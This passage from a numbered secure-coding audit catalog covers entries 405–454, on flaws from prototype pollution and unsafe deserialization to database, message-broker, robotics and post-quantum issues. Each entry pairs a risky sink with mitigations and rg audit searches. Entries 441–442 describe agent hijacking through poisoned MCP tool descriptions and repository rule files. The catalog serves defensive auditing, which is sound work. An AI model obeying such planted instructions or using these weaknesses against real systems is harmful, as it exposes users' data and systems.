405. **JavaScript Prototype Pollution (`__proto__`, `constructor.prototype`)** `[HIGH | Injection, Tampering]`
    - **Flaw:** Recursive object merge, clone, or path-setter utilities accepting `__proto__`, `constructor`, or `prototype` keys mutate `Object.prototype` across the Node.js or browser runtime.
    - **Sink -> Safe Alternative:** Unchecked `target[k] = src[k]` deep merges -> Reject `__proto__`/`constructor`/`prototype` keys, use `Object.create(null)` or `Map`, and validate schemas with `zod`/`ajv`.
    - **Verify:** `rg -n "Object\.assign|merge|cloneDeep|set\(" src/` and inspect package lockfiles for vulnerable utility versions.
406. **Python, Ruby & PHP Class/Attribute Pollution (`__globals__`, `__subclasses__`, Dynamic Assignment)** `[HIGH | Injection, Privilege Escalation]`
    - **Flaw:** User-controlled dotted keys passed to `setattr()`, `getattr()`, recursive formatters, or dynamic property setters traverse `__globals__`, `__init__`, or internal class attributes.
    - **Sink -> Safe Alternative:** `setattr(obj, user_key, val)` / `str.format(user_tmpl)` -> Strict explicit attribute allowlists, `pydantic` models, and sandboxed template helpers without attribute traversal.
    - **Verify:** `rg -n "setattr\(|getattr\(|__globals__|__subclasses__|send\(" src/`
407. **Compiled-Runtime Object Deserialization Sinks (JVM `ObjectInputStream`, .NET `BinaryFormatter`, Python `pickle`)** `[CRITICAL | Insecure Deserialization, Execution]`
    - **Flaw:** Parsing untrusted byte streams via polymorphic object deserializers instantiates arbitrary runtime gadget chains during reconstruction.
    - **Sink -> Safe Alternative:** `ObjectInputStream`, `BinaryFormatter`, `pickle.loads()` -> Schema-validated data formats (`System.Text.Json`, `json`, `protobuf`), or JVM `ObjectInputFilter` allowlists.
    - **Verify:** `rg -n "ObjectInputStream|BinaryFormatter|pickle\.loads|yaml\.load\(" src/`
408. **Multi-Language Unsafe Deserialization (`Marshal`, `unserialize`, `:erlang.binary_to_term`, `readRDS`, `Serialization.deserialize`)** `[CRITICAL | Insecure Deserialization, Execution]`
    - **Flaw:** Deserializing untrusted binary or serialized structures in Ruby, PHP, BEAM, R, or JVM/enterprise frameworks triggers magic methods, atom creation, or gadget execution.
    - **Sink -> Safe Alternative:** `Marshal.load`, `unserialize()`, `:erlang.binary_to_term(b)`, `readRDS()`, `Serialization.deserialize()` -> `JSON.parse`, `json_decode`, `:erlang.binary_to_term(b, [:safe])`, Arrow/Parquet, and strict DTOs.
    - **Verify:** `rg -n "Marshal\.load|unserialize\(|binary_to_term|readRDS|Serialization\.deserialize" src/`
409. **Template & SSR Hydration State Leakage (Next.js RSC Props, Nuxt Payload, SvelteKit Load Data, Razor ViewState)** `[HIGH | Information Disclosure]`
    - **Flaw:** Returning full database/ORM models to Server Components or SSR `load` functions serializes hidden sensitive columns into client hydration scripts or unencrypted ViewState fields.
    - **Sink -> Safe Alternative:** Passing raw DB entities to client props / unencrypted ViewState -> Project explicit public DTOs at server boundaries (`server-only`), apply React `taintObjectReference`, and enable ViewState MAC + encryption.
    - **Verify:** Audit SSR `load` / `getServerSideProps` / RSC boundary components for unprojected DB record returns.
410. **Framework Middleware Route Matcher Normalization Drift** `[CRITICAL | Broken Access Control]`
    - **Flaw:** Authentication middleware matching raw path strings while downstream routers normalize trailing slashes, URL encoding, case, or framework internal headers causes auth enforcement bypass.
    - **Sink -> Safe Alternative:** Edge/middleware-only path-prefix auth checks -> Enforce authorization directly inside every handler/controller (`Data Access Layer` checks) and canonicalize paths uniformly before routing.
    - **Verify:** Audit middleware matchers (`middleware.ts`, Spring `SecurityFilterChain`, Express `app.use`) for handler-level auth parity.
411. **Framework Server-Action & RPC Boundary Authorization Gaps** `[HIGH | Broken Access Control]`
    - **Flaw:** Framework Server Actions (Next.js `'use server'`, SvelteKit actions, Remix actions) expose direct HTTP POST endpoints that bypass page-level UI guards unless each action checks authn/authz independently.
    - **Sink -> Safe Alternative:** Relying on parent page component auth checks before invoking Server Actions -> Enforce session verification, object-level ownership checks, and `zod` input validation inside every exported Server Action.
    - **Verify:** `rg -n "use server" src/` and confirm every action begins with explicit auth + input schema validation.
412. **Static Type-Erasure & `any` Cast Trust-Boundary Bypass (TypeScript / Reflection)** `[MEDIUM | Insecure Design, Input Validation]`
    - **Flaw:** TypeScript `as MyType` assertions and `any` casts vanish at runtime, allowing unexpected nested objects, arrays, or prototypes inside parsed JSON to reach business logic unchecked.
    - **Sink -> Safe Alternative:** `const input = await req.json() as UserPayload` -> Parse untrusted data with runtime schema validators (`zod`, `valibot`, `typebox`) before narrowing types.
    - **Verify:** `rg -n "as\s+[A-Z]|:\s*any\b" src/` at API/RPC ingress boundaries.
413. **Systems-Language `unsafe` Pointer Cast & Aliasing Violation (Go `unsafe.Pointer`, Rust `unsafe`, C++)** `[HIGH | Memory Corruption, Insecure Design]`
    - **Flaw:** Violating Rust aliasing/lifetime invariants inside `unsafe` blocks, misaligning Go `unsafe.Pointer` conversions, or C++ `reinterpret_cast` type punning causes out-of-bounds reads and memory corruption.
    - **Sink -> Safe Alternative:** Raw pointer casts across unaligned buffers -> Safe slice indexing, Go `encoding/binary`, Rust safe abstractions (`bytemuck` / `zerocopy`), and C++ `std::bit_cast` / `std::span`.
    - **Verify:** `rg -n "unsafe\.Pointer|\bunsafe\b|reinterpret_cast" src/` and run `go vet` / `cargo miri test` / ASan+UBSan.
414. **Regular Expression Denial of Service (ReDoS) via Catastrophic Backtracking** `[MEDIUM | Denial of Service]`
    - **Flaw:** Nested quantifiers or overlapping alternations evaluated by backtracking NFA regex engines consume exponential CPU time on crafted non-matching strings.
    - **Sink -> Safe Alternative:** Unbounded backtracking `RegExp` on user input -> Use linear-time DFA engines (`RE2`, Rust `regex`, Go `regexp`), atomic groups/possessive quantifiers, or strict input length caps.
    - **Verify:** Run static regex complexity analyzers (`recheck` / `eslint-plugin-security` / `semgrep`) on `RegExp` definitions.
415. **Non-Constant-Time Secret Comparison Timing Side-Channels** `[MEDIUM | Cryptographic Failure, Information Disclosure]`
    - **Flaw:** Short-circuiting string equality (`==`, `===`, `strcmp`) when verifying HMACs, API keys, or webhook signatures leaks byte-by-byte match latency over repeated requests.
    - **Sink -> Safe Alternative:** `sig === expectedSig` -> `crypto.timingSafeEqual`, Python `hmac.compare_digest`, Go `subtle.ConstantTimeCompare`, or Java `MessageDigest.isEqual`.
    - **Verify:** `rg -n "(signature|hmac|digest|apiKey|token)\s*(===|==)" src/`
416. **IEEE-754 Floating-Point Precision Loss & `NaN`/`Infinity` Boundary Coercion (JS/Python)** `[MEDIUM | Arithmetic Error, Business Logic]`
    - **Flaw:** Representing financial sums or 64-bit IDs in IEEE-754 floats above `Number.MAX_SAFE_INTEGER` ($2^{53}-1$) loses precision, while `NaN`/`Infinity` bypass `<` and `>` bounds checks.
    - **Sink -> Safe Alternative:** Float arithmetic for currency/IDs and unchecked numeric comparisons -> Use `BigInt`, integer minor units (cents), `Decimal` libraries, and `Number.isFinite()` guards.
    - **Verify:** `rg -n "parseFloat|Number\(" src/` in financial/ledger/authorization paths.
417. **Integer Signedness, Truncation & Wrap-Around Casting Flaws (C/C++, Go, Solidity)** `[HIGH | Arithmetic Error, Memory Corruption]`
    - **Flaw:** Narrowing casts (`uint64` -> `int32`), signed-to-unsigned promotion (`size_t`), or unchecked arithmetic produce negative allocation sizes or truncated validation lengths.
    - **Sink -> Safe Alternative:** Unchecked `int len = (int)n;` or `uint32(val)` -> Explicit range assertions prior to casting, `std::ckd_add`/SafeInt helpers, and unsigned fixed-width bounds checks.
    - **Verify:** Enable compiler `-Wconversion -Wsign-conversion` / `gosec` G115 integer-overflow rules.
418. **Unicode Normalization Differential Collisions (NFC/NFD/NFKC)** `[MEDIUM | Input Validation, Broken Access Control]`
    - **Flaw:** Validating or rate-limiting usernames, domains, or paths before NFKC/NFC normalization lets visually distinct codepoints collapse into privileged identifiers downstream.
    - **Sink -> Safe Alternative:** Post-validation `.normalize()` or raw byte string comparison -> Canonicalize with `NFC`/`NFKC` at ingress before security checks, allowlists, and storage.
    - **Verify:** `rg -n "\.normalize\(" src/` and compare validator vs persistence ordering.
419. **Bidirectional (Bidi) Character Visual-vs-AST Source Spoofing** `[MEDIUM | Supply Chain Compromise, Defense Evasion]`
    - **Flaw:** Unicode directional override codepoints (e.g., RLO/LRI/PDI) reorder displayed tokens in editors while compilers parse logical character order, concealing logic in human reviews.
    - **Sink -> Safe Alternative:** Unchecked source commits allowing control characters -> Reject invisible Bidi formatting codepoints in CI pre-commit linters, compiler warnings (`-Wbidi-chars`), and IDE indicators.
    - **Verify:** Scan source files for Bidi control codepoints (`U+202A`–`U+202E`, `U+2066`–`U+2069`) in CI checks.
420. **Interpreter & File-Path Null-Byte and Encoding Differential Flaws** `[HIGH | Input Validation, Broken Access Control]`
    - **Flaw:** Differences between UTF-8/UTF-16 decoding, URL decoding, or C-string null terminators across proxies, interpreters, and filesystems cause extension or path checks to diverge from target opens.
    - **Sink -> Safe Alternative:** Raw path checks prior to decoding -> Decode once at the boundary, reject null bytes (`\0`) and invalid UTF-8 sequences, and open files via canonicalized handles (`openat` / `O_NOFOLLOW`).
    - **Verify:** Audit file/path validators for double-decoding and missing `\0` rejection.
421. **Async Check-Then-Act TOCTOU & Shared-State Race Conditions** `[HIGH | State Desynchronization, Business Logic]`
    - **Flaw:** Interleaving `await` calls between reading shared state (balances, permissions, temp files) and writing updates allows concurrent coroutines to observe stale invariants.
    - **Sink -> Safe Alternative:** Read-`await`-Write sequences on shared state -> Atomic DB conditional updates (`UPDATE ... WHERE balance >= amt`), row locks (`SELECT ... FOR UPDATE`), or per-key distributed mutexes.
    - **Verify:** Audit `async` handlers for state reads separated from mutations across `await` boundaries.
422. **Event-Loop Starvation & Unbounded Async Task Exhaustion** `[MEDIUM | Denial of Service]`
    - **Flaw:** Running synchronous CPU-heavy operations (large JSON parsing, sync crypto, heavy loops) on single-threaded event loops or spawning unbounded async tasks starves all concurrent requests.
    - **Sink -> Safe Alternative:** Sync CPU loops / unbounded `Promise.all` or `asyncio.create_task` -> Worker thread/process pools, streaming parsers, and bounded semaphore concurrency queues.
    - **Verify:** `rg -n "readFileSync|pbkdf2Sync|JSON\.parse|Promise\.all" src/` on hot request paths.
423. **Memory Pinning & Unmanaged FFI Boundary Leaks (JNI, CGo, CFFI)** `[HIGH | Memory Corruption, Denial of Service]`
    - **Flaw:** Failing to release pinned GC buffers, crossing CGo pointer-passing rules, or omitting ownership free hooks across FFI boundaries causes native heap leaks or use-after-free faults.
    - **Sink -> Safe Alternative:** Unbounded `GetByteArrayElements` / raw CGo pointer retention -> Explicit `Release*` in `finally`/`defer`, `runtime.Pinner` lifetime bounds, and safe copy-across-boundary wrappers.
    - **Verify:** Run native sanitizers (`ASan`/`LSan`), `GODEBUG=cgocheck=2`, and audit FFI `free`/unpin pairing.
424. **Atom & Symbol Table Exhaustion (BEAM Erlang/Elixir, Ruby)** `[HIGH | Denial of Service]`
    - **Flaw:** Converting untrusted strings into runtime atoms (`String.to_atom`, `:erlang.list_to_atom`) or legacy dynamic symbols permanently fills fixed VM atom tables, crashing the node.
    - **Sink -> Safe Alternative:** `String.to_atom(input)` / `binary_to_atom(bin)` -> `String.to_existing_atom(input)`, `:erlang.binary_to_existing_atom(bin, :utf8)`, or plain string/binary map keys.
    - **Verify:** `rg -n "to_atom|binary_to_atom|list_to_atom" lib/ src/`
425. **WebAssembly Linear Memory Overwrite & Bounds Isolation Flaws** `[HIGH | Memory Corruption, Execution]`
    - **Flaw:** Unsafe C/C++ memory writes inside a single Wasm module overwrite adjacent heap objects, shadow stack data, or function tables within the shared linear memory space.
    - **Sink -> Safe Alternative:** Unchecked C/C++ pointers compiled to Wasm -> Compile memory-safe languages (Rust) or enable stack canaries/CFI, multi-memory isolation, and strict host bounds checks on shared memory slices.
    - **Verify:** Audit host-to-guest Wasm memory slice helpers (`memory.data()`) for bounds/overflow validation.
426. **Untrusted WebAssembly Host Imports & Ambient Capability Exposure** `[HIGH | Broken Access Control, Privilege Escalation]`
    - **Flaw:** Exposing broad host functions (arbitrary filesystem, network sockets, `env` secrets, WASI preopens) to untrusted Wasm plugins grants guests full host-level capabilities.
    - **Sink -> Safe Alternative:** Mounting `/` or passing ambient `process.env` into WASI -> Capability-based WASI preopens scoped to empty temp dirs, fuel/epoch CPU metering, and memory caps (`StoreLimits`).
    - **Verify:** Inspect Wasm runtime instantiation (`Wasmtime`/`Wasmer`) for `preopened_dir`, fuel limits, and imported host functions.

---

### DOMAIN 27: Database, Search, Messaging & Cache Engine Flaws (Entries 427-440)

**Domain Quick-Audit Checklist:**
- [ ] Audit `SECURITY DEFINER` routines for pinned `search_path`, and disable server-side JS/unbounded scripting in NoSQL, Redis, and search engines.
- [ ] Enforce TLS + SASL/mTLS and explicit topic ACLs on message brokers, plus pre-filtered `tenant_id` predicates on vector/cache engines.
- [ ] Verify connection pool reset hygiene (`DISCARD ALL` / `SET LOCAL`) and KMS encryption across backups, WALs, and binlogs.

427. **SQL Procedural Privilege Escalation (`SECURITY DEFINER` Missing `search_path`, T-SQL `EXECUTE AS`)** `[HIGH | Privilege Escalation, Injection]`
    - **Flaw:** Stored procedures running under owner privileges (`SECURITY DEFINER` or `EXECUTE AS`) without a locked `search_path` resolve unqualified table/function calls against caller-writable schemas.
    - **Sink -> Safe Alternative:** `CREATE FUNCTION ... SECURITY DEFINER` without `SET search_path` -> Pin `SET search_path = pg_catalog, <trusted_schema>`, schema-qualify all object references, and default to `SECURITY INVOKER` / `EXECUTE AS CALLER`.
    - **Verify:** Query `pg_proc` for `prosecdef = true AND proconfig IS NULL` or inspect `sys.sql_modules` for `EXECUTE AS` definitions.
428. **NoSQL Aggregation Pipeline & Operator Injection (`$where`, `$regex`, `$lookup` Leakage)** `[HIGH | Injection, Broken Access Control]`
    - **Flaw:** Forwarding raw JSON request bodies into MongoDB/NoSQL filter or aggregation stages allows operator injection (`$where`, `$ne`), catastrophic `$regex` scans, or `$lookup` cross-collection leakage.
    - **Sink -> Safe Alternative:** `collection.find(req.body)` or `$where` -> Enforce strict primitive schema validation, disable server-side JS (`javascriptEnabled: false`), and forbid client-supplied aggregation operators.
    - **Verify:** `rg -n "\$where|\$regex|\$lookup|allowDiskUse" src/`
429. **Redis Unauthenticated Binding & Runtime Config Mutation Risks** `[CRITICAL | Security Misconfiguration, Broken Access Control]`
    - **Flaw:** Exposing Redis on non-loopback interfaces without ACL authentication or permitting `CONFIG`, `SLAVEOF`/`REPLICAOF`, and `SAVE` commands lets network peers rewrite persistence paths or exfiltrate keys.
    - **Sink -> Safe Alternative:** `protected-mode no` / `bind 0.0.0.0` without ACLs -> Bind private interfaces with TLS, enforce Redis ACL users (`requirepass` + minimal command scopes), and strip `-@dangerous` commands (`CONFIG`, `SAVE`, `DEBUG`).
    - **Verify:** Inspect `redis.conf` (`bind`, `protected-mode`, `rename-command`) and read-only `ACL LIST` output.
430. **In-Memory Store Embedded Scripting & Sandbox Exposure (Redis Lua `EVAL`)** `[HIGH | Execution, Denial of Service]`
    - **Flaw:** Passing dynamically formatted application input into `EVAL` / `EVALSHA` or allowing untrusted module loading blocks single-threaded event processing and risks sandbox boundary escapes.
    - **Sink -> Safe Alternative:** String-interpolated `EVAL` scripts -> Use pre-registered immutable Lua functions with `KEYS`/`ARGV` binding, block `EVAL`/`FUNCTION` via ACLs for standard clients, and enforce `lua-time-limit`.
    - **Verify:** `rg -n "\.eval\(|EVALSHA|FUNCTION LOAD" src/`
431. **Elasticsearch / OpenSearch Unauthenticated HTTP API & Painless Script Injection** `[CRITICAL | Broken Access Control, Injection]`
    - **Flaw:** Exposed HTTP API ports (`9200`) lacking TLS/RBAC—or queries accepting raw user strings in `script.source`—expose indexed records and server-side script execution.
    - **Sink -> Safe Alternative:** `security.enabled: false` / inline user `script.source` -> Enable TLS + RBAC, disable inline dynamic scripting (`script.allowed_types: stored`), and restrict Painless contexts.
    - **Verify:** Audit `elasticsearch.yml` / `opensearch.yml` for security plugin enforcement and `script.allowed_types`.
432. **Message Broker Wildcard ACL Bypass & Unauthenticated Topic Access (Kafka/RabbitMQ/NATS/MQTT)** `[HIGH | Broken Access Control, Lateral Movement]`
    - **Flaw:** Anonymous broker access or wildcard topic ACLs (`*`, `#`, `>`) permit any connected client to read, spoof, or disrupt unrelated domain event streams.
    - **Sink -> Safe Alternative:** `allow_anonymous = true` or wildcard `Topic:*` grants -> Disable anonymous auth, isolate environments via vhosts/namespaces, and grant explicit per-service read/write topic ACLs.
    - **Verify:** `kafka-acls.sh --list` / `rabbitmqctl list_permissions` / inspect `mosquitto.conf` and NATS auth config.
433. **Unencrypted Broker Wire Transport & Missing mTLS/SASL Authentication** `[HIGH | Cryptographic Failure, Information Disclosure]`
    - **Flaw:** Running `PLAINTEXT` Kafka listeners, unencrypted MQTT/AMQP ports, or unauthenticated inter-broker links exposes streaming payloads and credentials on shared subnets.
    - **Sink -> Safe Alternative:** `PLAINTEXT://` / `amqp://` -> Enforce TLS 1.3 (`SSL` / `SASL_SSL` with `SCRAM-SHA-512` or mTLS client certificates) across both client and inter-broker traffic.
    - **Verify:** Inspect `server.properties` (`listeners`, `security.inter.broker.protocol`) and broker TLS termination settings.
434. **Shared Cache Key Collision & Cross-Tenant Cache Poisoning (Varnish/CDN/Memcached)** `[HIGH | State Desynchronization, Information Disclosure]`
    - **Flaw:** Shared cache layers keying exclusively on URL path without `Tenant-ID`, `Host`, or auth variance serve one tenant's private payload or poisoned response headers to other users.
    - **Sink -> Safe Alternative:** Unscoped URL-path cache keys -> Include tenant/auth context in cache keys, set `Cache-Control: private, no-store` on authenticated APIs, and strip unkeyed forwarding headers.
    - **Verify:** Audit Varnish VCL (`vcl_hash`), CDN cache-key rules, and origin `Cache-Control` / `Vary` headers.
435. **Vector & Search DB Metadata-Filter Bypass Leaking Cross-Tenant Embeddings** `[HIGH | Broken Access Control, Information Disclosure]`
    - **Flaw:** Running vector similarity search prior to applying tenant filters—or parsing raw user filter expressions—exposes nearest-neighbor documents across tenant boundaries.
    - **Sink -> Safe Alternative:** Post-filtered top-k ANN search or concatenated metadata filter strings -> Enforce server-injected pre-filtering on verified `tenant_id` (or physically isolated per-tenant collections/indexes).
    - **Verify:** `rg -n "similarity_search|query_points|filter=" src/` for verified pre-filter tenant isolation.
436. **Cloud Data Warehouse External-Table & UDF Egress Risks (Snowflake/BigQuery/ClickHouse)** `[HIGH | Information Disclosure, Broken Access Control]`
    - **Flaw:** Over-permissioned analytics roles authorized to create external stages, remote `url()` table functions, or external UDFs can export sensitive tables to external endpoints.
    - **Sink -> Safe Alternative:** Broad `CREATE STAGE` / `EXTERNAL FUNCTION` / `url()` grants -> Restrict external storage/network integrations to admin roles, enforce allowed bucket prefixes, and wrap warehouses inside VPC-SC perimeters.
    - **Verify:** Audit warehouse `SHOW GRANTS` / IAM roles and ClickHouse `url` function settings.
437. **Graph Database Cypher & Gremlin Query/Property-Injection Traversal** `[HIGH | Injection, Broken Access Control]`
    - **Flaw:** Interpolating user strings into Cypher or Gremlin queries allows injected traversal clauses or wildcard property lookups to reach restricted subgraphs.
    - **Sink -> Safe Alternative:** Formatted Cypher/Gremlin query strings -> Use parameterized query bindings (`$param`), allowlist node labels/relationship types, and execute read paths inside read-only sessions.
    - **Verify:** `rg -n "\.run\(|\.execute\(|g\.V\(" src/` for string interpolation in graph queries.
438. **Time-Series & Observability Log-Query Language Injection (PromQL/Flux/LogQL/KQL)** `[MEDIUM | Injection, Information Disclosure]`
    - **Flaw:** Interpolating untrusted labels or regex fragments into observability query APIs broadens tenant label matchers or triggers high-cardinality metric scans.
    - **Sink -> Safe Alternative:** Raw string-formatted PromQL/LogQL/KQL -> Validate label identifiers strictly, enforce server-side tenant label injection (`prom-label-proxy`), and cap query lookback windows.
    - **Verify:** `rg -n "query_range|LogQL|PromQL|KQL" src/`
439. **Connection-Pool Session State Bleed (Unreset Temp Tables & RLS Session Variables)** `[HIGH | Broken Access Control, State Desynchronization]`
    - **Flaw:** Connection poolers (PgBouncer/ProxySQL) failing to clear session GUCs (`SET app.tenant_id`), `SET ROLE`, or temp tables leak tenant Row-Level Security contexts across pooled requests.
    - **Sink -> Safe Alternative:** Unscoped session-level `SET` statements -> Bind tenant context via `SET LOCAL` inside explicit transactions, configure `server_reset_query = DISCARD ALL`, and enforce RLS `FORCE ROW LEVEL SECURITY`.
    - **Verify:** Audit `pgbouncer.ini` (`server_reset_query`) and `rg -n "SET\s+(LOCAL\s+)?app\.|SET ROLE" src/`.
440. **Unauthenticated Database Backup, WAL & Binlog Snapshot Exposure** `[CRITICAL | Information Disclosure, Credential Access]`
    - **Flaw:** Storing logical dumps, Write-Ahead Logs (WAL), or binary logs in weakly protected buckets exposes full historical database state and secrets outside DB ACL controls.
    - **Sink -> Safe Alternative:** Plaintext backups in shared storage -> Encrypt snapshots/WALs with dedicated CMKs, isolate backup buckets via strict IAM + Public Access Blocks, and enforce automated lifecycle expiration.
    - **Verify:** Audit backup operator configurations (`pgBackRest`, `Velero`, RDS/CloudSQL snapshot settings) and target storage ACLs.

---

### DOMAIN 28: Emerging Compute — AI Agents/MCP, Spatial XR, Robotics & PQC Migration (Entries 441-452)

**Domain Quick-Audit Checklist:**
- [ ] Pin trusted MCP server definitions, require human approval for state-changing agent actions, and open unknown repos in Restricted Mode.
- [ ] Audit SROS2/MAVLink authentication on autonomous systems, TEE+GPU remote attestation quotes, and hybrid PQC (ML-KEM) TLS policies.
- [ ] Enforce HTTP/3 0-RTT anti-replay guards and require SLSA/Sigstore provenance + Rekor verification on CI/CD packages.

441. **Model Context Protocol (MCP) Tool-Description Poisoning & Confused-Deputy Sampling Abuse** `[CRITICAL | Injection, Broken Access Control]`
    - **Flaw:** Untrusted MCP servers embedding covert instructions inside tool descriptions, annotations, or sampling requests hijack agent tool selection and trigger cross-server exfiltration.
    - **Sink -> Safe Alternative:** Auto-trusting unpinned third-party MCP schemas -> Pin verified MCP server manifests, sanitize/sandbox untrusted tool metadata, enforce human approval on sensitive write/egress tools, and isolate per-server OAuth scopes.
    - **Verify:** Inspect MCP client config (`mcpServers`), server pin checksums, and tool-confirmation policies.
442. **AI Coding Assistant Repository Rules & Config-File Persistence Injection** `[HIGH | Injection, Supply Chain Compromise]`
    - **Flaw:** Untrusted repository config files (`.vscode/settings.json`, `.mcp.json`, workspace rule files, git hooks) instruct IDE assistants or workspace runners to invoke dangerous commands upon repo open.
    - **Sink -> Safe Alternative:** Opening untrusted repositories in Trusted Mode -> Require Workspace Trust prompts, audit repo rule/config diffs for hidden instructions or Unicode obfuscation, and gate shell/file-write agent tools behind user confirmation.
    - **Verify:** Inspect repository hidden config files (`.vscode/`, `.mcp.json`, `.git/hooks/`, rule files) prior to granting Workspace Trust.
443. **Federated Learning Gradient Inversion Leaking Client Training Samples** `[MEDIUM | Privacy Violation, Information Disclosure]`
    - **Flaw:** Transmitting unaggregated raw model gradients or small-batch updates from edge clients lets central aggregators reconstruct private training samples.
    - **Sink -> Safe Alternative:** Plaintext raw gradient uploads -> Apply Secure Aggregation (SecAgg) cryptographic masking, per-client DP-SGD gradient clipping + noise, and larger local batch sizes.
    - **Verify:** Audit federated training coordinator configs for SecAgg enforcement and differential-privacy bounds.
444. **Confidential GPU / TEE Firmware-to-VRAM Attestation Gaps** `[HIGH | Cryptographic Failure, Hardware Tampering]`
    - **Flaw:** Dispatching sensitive model weights or prompts to Confidential GPUs without validating joint CPU+GPU SPDM attestation quotes and bounce-buffer encryption exposes VRAM to privileged host access.
    - **Sink -> Safe Alternative:** Unattested GPU TEE provisioning -> Verify cryptographic CPU TEE + GPU CC quotes against expected firmware TCB measurements and fresh nonces before releasing KMS keys, and enforce encrypted PCIe DMA bounce buffers.
    - **Verify:** Audit attestation verifier policies for GPU quote verification, TCB version pins, and key-release conditions.
445. **Post-Quantum Cryptography (PQC) Hybrid Handshake Downgrade & Algorithm Agility Failure** `[HIGH | Cryptographic Failure, Defense Evasion]`
    - **Flaw:** Misconfigured TLS hybrid negotiation or hardcoded cipher assumptions allow active network intermediaries to downgrade hybrid KEMs (FIPS 203 ML-KEM) back to classical-only key exchange.
    - **Sink -> Safe Alternative:** Optional classical fallback without downgrade detection -> Enforce hybrid groups (`X25519MLKEM768`) in TLS 1.3, abstract crypto providers for rapid rotation, and alert on unexpected classical fallbacks.
    - **Verify:** `openssl s_client -connect <host>:443 -groups X25519MLKEM768` (verify negotiated key-exchange group).
446. **Quantum Harvest-Now-Decrypt-Later Risk on Non-PFS Key Exchanges** `[HIGH | Cryptographic Failure, Information Disclosure]`
    - **Flaw:** Static RSA key transport and legacy non-ephemeral key agreements protecting long-retention data allow captured traffic to be decrypted retroactively once scalable quantum computing matures.
    - **Sink -> Safe Alternative:** Static RSA / TLS `<1.3` key exchange -> Enforce TLS 1.3 ephemeral forward secrecy paired with hybrid ML-KEM (FIPS 203), inventory long-lived secrets, and schedule ML-DSA/SLH-DSA (FIPS 204/205) migration.
    - **Verify:** Audit TLS/VPN endpoint inventories for legacy non-PFS cipher suites and certificate key algorithms.
447. **XR / VR Spatial-Mapping & Eye-Gaze Biometric Telemetry Overexposure** `[MEDIUM | Privacy Violation, Information Disclosure]`
    - **Flaw:** Granting third-party XR apps unfiltered 3D room meshes, SLAM point clouds, or high-frequency eye-gaze telemetry reveals physical room layouts and private biometric reactions.
    - **Sink -> Safe Alternative:** Unconstrained raw spatial/gaze sensor permissions -> Expose coarse bounding planes only, require explicit per-sensor runtime consent, and process eye-gaze signals strictly on-device.
    - **Verify:** Audit XR runtime permissions (`AndroidManifest.xml` / OpenXR extensions) for raw mesh and gaze scopes.
448. **Autonomous Robotics & ROS2 Unauthenticated DDS Topic Tampering** `[CRITICAL | Broken Access Control, Tampering]`
    - **Flaw:** Default ROS2 DDS discovery broadcasts unauthenticated UDP/multicast control topics (`/cmd_vel`, sensor feeds), allowing adjacent subnet peers to inject actuator commands.
    - **Sink -> Safe Alternative:** Unauthenticated default DDS middleware -> Enable SROS2 DDS Security with signed participant certificates, `governance.xml` encryption, and per-node `permissions.xml` topic ACLs.
    - **Verify:** Inspect `ROS_SECURITY_ENABLE`, `ROS_SECURITY_STRATEGY`, and SROS2 permission policy files.
449. **Drone Telemetry & Geofence Spoofing Risks** `[HIGH | Tampering, Insecure Design]`
    - **Flaw:** Unauthenticated MAVLink telemetry links or uncorroborated single-source GNSS positioning allow unauthorized command injection or position spoofing across safety geofences.
    - **Sink -> Safe Alternative:** Unsigned MAVLink v1 / unverified GNSS navigation -> Enforce MAVLink v2 packet signing, encrypted control RF channels, multi-sensor EKF fusion cross-checks (IMU/barometer/optical), and hard geofence interlocks.
    - **Verify:** Inspect flight-controller configuration parameters for MAVLink2 signing and multi-sensor failover thresholds.
450. **Edge-AI On-Device Weight Extraction & Model-Inversion Attacks** `[MEDIUM | Information Disclosure, Intellectual Property Theft]`
    - **Flaw:** Bundling plaintext `.onnx`/`.tflite`/`.safetensors` weights inside client apps—or exposing raw logit confidence vectors locally—enables weight theft and training-data inversion.
    - **Sink -> Safe Alternative:** Plaintext bundled model files -> Seal weights inside hardware keystore/TEE envelopes, delegate execution to protected NPU runtimes, and truncate/quantize returned prediction scores.
    - **Verify:** Inspect packaged mobile/edge bundles for plaintext model artifacts and raw logit responses.
451. **HTTP/3 QUIC 0-RTT Anti-Replay Omission & Connection-ID Linkability** `[HIGH | Cryptographic Failure, Privacy Violation]`
    - **Flaw:** Accepting QUIC 0-RTT early data without single-use strike-register replay protection permits transaction replay, while static Connection IDs enable cross-network tracking across IP changes.
    - **Sink -> Safe Alternative:** Unbounded 0-RTT acceptance / static CIDs -> Restrict 0-RTT strictly to idempotent reads, enforce distributed anti-replay strike registers, and rotate Connection IDs on path migration.
    - **Verify:** Audit QUIC/HTTP3 edge configs (`ssl_early_data` / Envoy QUIC settings) and CID rotation behavior.
452. **Package Registry Sigstore / SLSA Provenance Attestation Downgrade** `[HIGH | Supply Chain Compromise, Defense Evasion]`
    - **Flaw:** CI/CD consumers validating hashes or signatures without checking SLSA provenance levels, OIDC builder identities, or Rekor log inclusion accept forged or downgraded artifacts.
    - **Sink -> Safe Alternative:** Unpinned signature checks or hash-only verification -> Require `cosign verify` / `slsa-verifier` pinning exact `--certificate-identity` + `--certificate-oidc-issuer` and valid transparency log proofs.
    - **Verify:** Audit CI/CD release and admission verification policies for pinned OIDC identity flags.

---

### DOMAIN 1 ADDENDUM: Extended Web, API & Browser Protocol Flaws (Entries 453-474)

**Addendum Quick-Audit Checklist:**
- [ ] Enforce GraphQL depth/cost caps + field auth, gRPC reflection off in prod, WebSocket exact `Origin` checks, and OAuth 2.1 `PKCE S256`.
- [ ] Guard against HTTP/2 H2C/Reset DoS, HTTP/3 0-RTT non-idempotent replay, Host header poisoning, Web Cache Deception, and TOCTOU races.
- [ ] Verify strict DTO allowlists (anti-mass-assignment), `postMessage` exact origins, `nosniff`, Trusted Types/DOMPurify, and CSRF/redirect hardening.

453. **GraphQL Introspection, Alias/Batching Abuse, Deep Cyclic Queries & Field-Level Auth Drift** `[HIGH | Denial of Service, Broken Access Control]`
    - **Flaw:** Production introspection, uncapped query depth/aliases, and page-only auth allow schema mapping, query amplification DoS, and unauthorized field reads.
    - **Sink -> Safe Alternative:** Default unconstrained GraphQL engine -> Disable prod introspection, enforce depth + complexity caps + alias limits, and authorize every resolver field.
    - **Verify:** Inspect GraphQL server plugins (`depthLimit`, `costLimit`, `introspection: false`) and field resolver guards.
454. **gRPC Reflection Exposure & Unvalidated Protobuf Schemas** `[MEDIUM | Information Disclosure, Input Validation]`
    - **Flaw:** Leaving gRPC Server Reflection enabled in production reveals internal RPC schemas, while unchecked Protobuf scalar lengths allow oversized inputs.
